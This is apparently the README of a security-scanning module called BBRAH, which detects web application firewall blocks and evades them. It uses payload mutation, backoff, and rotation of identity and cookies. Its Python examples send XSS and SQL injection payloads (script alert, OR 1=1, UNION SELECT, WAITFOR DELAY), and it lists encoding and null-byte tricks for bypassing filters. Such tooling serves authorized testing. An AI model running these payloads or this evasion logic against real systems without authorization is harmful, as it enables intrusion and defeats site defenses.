# BBRAH Self-Healing Block Recovery Engine

## Overview

The **Self-Healing Block Recovery Engine** is an advanced WAF bypass system that automatically detects and recovers from request blocks during security scans. It uses adaptive payload mutation, exponential backoff, and strategy escalation to maintain scan continuity even against aggressive WAFs.

### Key Features

- **Automatic Block Detection**: Identifies 8 types of blocks (403, 429, 503, CAPTCHA, keyword stripping, etc.)
- **Hash-Based WAF Profiling**: Learns target's block page signatures using MD5 hashing
- **KMP Keyword Detection**: Uses Knuth-Morris-Pratt algorithm to find filtered keywords
- **7 Mutation Techniques**: Case randomization, encoding, comment insertion, null bytes, etc.
- **Adaptive Strategy Selection**: Chooses optimal recovery approach based on block type
- **Exponential Backoff**: Intelligent rate-limit handling with cooldown multipliers
- **Strategy Escalation**: Progresses through mutate → backoff → rotate → change_endpoint
- **Sandbox Re-validation**: Isolated payload testing before deployment

## Architecture

```
┌─────────────────────────────────────────────────────────────┐
│                    HealingRequestSender                      │
│  Wraps HTTP requests with automatic recovery                 │
└────────────────────┬────────────────────────────────────────┘
                     │ send(method, url, payload, param)
                     ▼
┌─────────────────────────────────────────────────────────────┐
│                    SelfHealingEngine                         │
│  ┌──────────────────────────────────────────────────────┐   │
│  │ 1. Detect Block                                       │   │
│  │    - Check status codes (403/429/503)                │   │
│  │    - Compare response hash vs profiled blocks        │   │
│  │    - Analyze payload reflection                       │   │
│  └──────────────────────────────────────────────────────┘   │
│                          │                                   │
│                          ▼                                   │
│  ┌──────────────────────────────────────────────────────┐   │
│  │ 2. Build Recovery Plan                                │   │
│  │    - Identify blocked keywords (KMP algorithm)       │   │
│  │    - Select strategy based on block type             │   │
│  │    - Generate mutated payload                         │   │
│  └──────────────────────────────────────────────────────┘   │
│                          │                                   │
│                          ▼                                   │
│  ┌──────────────────────────────────────────────────────┐   │
│  │ 3. Execute Recovery                                   │   │
│  │    - Apply cooldown if needed                        │   │
│  │    - Retry with mutated payload                      │   │
│  │    - Escalate strategy if stuck                      │   │
│  └──────────────────────────────────────────────────────┘   │
└─────────────────────────────────────────────────────────────┘
                     │
         ┌───────────┼───────────┐
         ▼           ▼           ▼
┌─────────────┐ ┌──────────┐ ┌──────────────┐
│ WAFHash     │ │ Keyword  │ │ Payload      │
│ Profiler    │ │ Detector │ │ Mutator      │
│             │ │ (KMP)    │ │              │
│ - Sends     │ │          │ │ - case_rand  │
│   dangerous │ │ - finds  │ │ - url_encode │
│   payloads  │ │   missing │ │ - html_ent   │
│ - Hashes    │ │   chars  │ │ - unicode    │
│   responses │ │ - groups │ │ - comments   │
│ - Identifies│ │   keywords│ │ - whitespace │
│   block sigs│ │          │ │ - null_bytes │
└─────────────┘ └──────────┘ └──────────────┘
```

## Usage

### Basic Example

```python
from modules.self_healing import SelfHealingEngine, HealingRequestSender

# Initialize engine
engine = SelfHealingEngine()

# Profile target WAF behavior (optional but recommended)
engine.profile_target("https://target.com/search", param="q")

# Create healing request sender
sender = HealingRequestSender(engine)

# Send payload with automatic recovery
resp, plan = sender.send(
    method="GET",
    url="https://target.com/search",
    payload="<script>alert(1)</script>",
    param="q"
)

if plan:
    print(f"Block detected and recovered!")
    print(f"Strategy: {plan.strategy}")
    print(f"Mutated payload: {plan.mutated_payload}")
else:
    print(f"Success! Status: {resp.status_code}")
```

### Advanced: Custom Session with Headers

```python
import requests
from modules.self_healing import SelfHealingEngine, HealingRequestSender

# Create custom session with headers/cookies
session = requests.Session()
session.headers.update({
    "User-Agent": "Mozilla/5.0 ...",
    "Cookie": "session=abc123",
    "X-Custom-Header": "value"
})

engine = SelfHealingEngine()
engine.profile_target("https://api.target.com/v1/users", param="id")

sender = HealingRequestSender(engine, session=session)

# Test SQL injection with recovery
payloads = [
    "' OR 1=1--",
    "UNION SELECT NULL,NULL,NULL--",
    "'; WAITFOR DELAY '0:0:5'--"
]

for payload in payloads:
    resp, plan = sender.send("GET", "https://api.target.com/v1/users", 
                             payload, param="id")
    if plan:
        print(f"[!] Recovered from block: {plan.strategy}")
    else:
        print(f"[✓] Payload succeeded: {resp.status_code}")
```

### Async Sandbox Validation

```python
import asyncio
from modules.self_healing import SelfHealingEngine

async def validate_payload(payload):
    """Custom validation function for sandbox testing."""
    # Your vulnerability verification logic here
    return True  # Return True if payload triggers vuln

engine = SelfHealingEngine()

# Validate mutated payload in sandbox before deployment
is_valid = await engine.sandbox_revalidate(
    payload="<script>alert(1)</script>",
    validation_fn=validate_payload,
    timeout=30.0
)

if is_valid:
    print("Payload validated - safe to deploy")
else:
    print("Payload failed validation - do not use")
```

## Block Types

| Type | Description | Default Strategy |
|------|-------------|------------------|
| `HTTP_403` | Forbidden response | Mutate payload |
| `HTTP_429` | Rate limited | Exponential backoff |
| `HTTP_503` | Service unavailable | Backoff + retry |
| `EMPTY_RESPONSE` | Response < 100 bytes | Mutate payload |
| `KEYWORD_STRIPPED` | Payload removed from response | Keyword detection + mutate |
| `CONNECTION_RESET` | TCP connection reset | Mutate + retry |
| `CAPTCHA` | CAPTCHA challenge detected | Rotate identity |
| `REDIRECT` | Redirect to home/login | Change endpoint |

## Mutation Techniques

### 1. Case Randomization
```python
Input:  "SELECT * FROM users"
Output: "SeLeCt * FrOm UsErS"
```

### 2. Double URL Encoding
```python
Input:  "' OR 1=1--"
Output: "%2527%20OR%201%253D1--"
```

### 3. HTML Entity Encoding
```python
Input:  "<script>alert(1)</script>"
Output: "&lt;script&gt;alert&#40;1&#41;&lt;/script&gt;"
```

### 4. Unicode Escape
```python
Input:  "alert"
Output: "\\u0061\\u006c\\u0065\\u0072\\u0074"
```

### 5. Comment Obfuscation (SQL)
```python
Input:  "SELECT * FROM"
Output: "SE/**/LECT * FR/**/OM"
```

### 6. Whitespace Variation
```python
Input:  "SELECT * FROM"
Output: "SELECT\t*\nFROM"
```

### 7. Null Byte Injection
```python
Input:  "admin"
Output: "a%00d%00m%00i%00n"
```

## Strategy Escalation Flow

```
First Block Detected
        │
        ▼
┌───────────────────┐
│ Strategy: MUTATE  │ ──(fail x2)──┐
│ - Mask keywords   │               │
│ - Apply encoding  │               │
└───────────────────┘               │
        │                           ▼
        │ (success)        ┌───────────────────┐
        ▼                  │ Strategy: BACKOFF │ ──(fail x3)──┐
┌───────────────────┐      │ - Cooldown 2-120s │               │
│ Request Succeeds  │      │ - Exponential mult│               │
└───────────────────┘      └───────────────────┘               │
                                 │                              ▼
                                 │ (success)           ┌───────────────────────┐
                                 ▼                     │ Strategy: ROTATE_ID   │
                          ┌───────────────────┐        │ - Change cookies      │
                          │ Request Succeeds  │        │ - Rotate headers      │
                          └───────────────────┘        │ - Switch user-agent   │
                                                       └───────────────────────┘
                                                                │ (fail x4)
                                                                ▼
                                                       ┌───────────────────────┐
                                                       │ Strategy: CHANGE_EP   │
                                                       │ - Try alternative URL │
                                                       │ - Different parameter │
                                                       │ - API version switch  │
                                                       └───────────────────────┘
```

## Configuration Options

### Engine Constants

```python
class SelfHealingEngine:
    MAX_RECOVERY_ATTEMPTS = 5      # Max retries per request
    COOLDOWN_BASE = 2.0            # Initial backoff (seconds)
    COOLDOWN_MAX = 120.0           # Maximum backoff cap
```

### Customizing Behavior

```python
engine = SelfHealingEngine()

# Adjust retry limits
engine.MAX_RECOVERY_ATTEMPTS = 10

# Modify cooldown parameters
engine.COOLDOWN_BASE = 5.0
engine.COOLDOWN_MAX = 300.0

# Pre-profile multiple parameters
engine.profile_target("https://target.com", param="search")
engine.profile_target("https://target.com", param="q")
engine.profile_target("https://target.com", param="id")
```

## Integration with BBRAH Scanners

The self-healing engine integrates seamlessly with existing BBRAH scanners:

```python
# In your scanner module
from modules.self_healing import SelfHealingEngine, HealingRequestSender

class MyScanner:
    def __init__(self, target):
        self.target = target
        self.engine = SelfHealingEngine()
        self.engine.profile_target(target, param="input")
        self.sender = HealingRequestSender(self.engine)
    
    def scan(self, payloads):
        results = []
        for payload in payloads:
            resp, plan = self.sender.send("GET", self.target, payload, param="input")
            
            result = {
                "payload": payload,
                "status": resp.status_code,
                "recovered": plan is not None,
                "strategy": plan.strategy if plan else None,
                "vulnerable": self.check_vuln(resp)
            }
            results.append(result)
        
        return results
```

## Performance Considerations

- **WAF Profiling**: Adds ~15 initial requests (one-time cost)
- **KMP Detection**: O(n+m) complexity - negligible overhead
- **Mutation Generation**: <1ms per mutation
- **Cooldown Delays**: Configurable, default 2-120s exponential
- **Memory**: ~100KB per engine instance (stores recovery history)

## Best Practices

1. **Always Profile First**: Run `profile_target()` before scanning to learn WAF signatures
2. **Use Persistent Sessions**: Pass custom `requests.Session` with headers/cookies
3. **Monitor Recovery History**: Check `engine.recovery_history` for patterns
4. **Reset Cooldown on Success**: Automatically done, but be aware of multiplier effects
5. **Combine with Other Modules**: Use alongside WAF fingerprinting for better results

## Troubleshooting

### Issue: Continuous 429 blocks
**Solution**: Increase `COOLDOWN_BASE` or reduce scan concurrency

### Issue: Payload mutations not working
**Solution**: Add custom mutation techniques to `PayloadMutator.ALL_MUTATIONS`

### Issue: False positive block detection
**Solution**: Adjust `detect_block()` thresholds or add custom block signatures

### Issue: Recovery taking too long
**Solution**: Reduce `MAX_RECOVERY_ATTEMPTS` or skip profiling for known-permissive targets

## License & Attribution

This module adapts patterns from:
- **Fenjing** (MIT): WAF hash profiling, KMP keyword detection, payload generation
- **vlnr** (MIT): Sandbox re-validation pattern
- **cortisol** (MIT): Multi-encoding mutation techniques

All code has been significantly modified and enhanced for BBRAH integration.
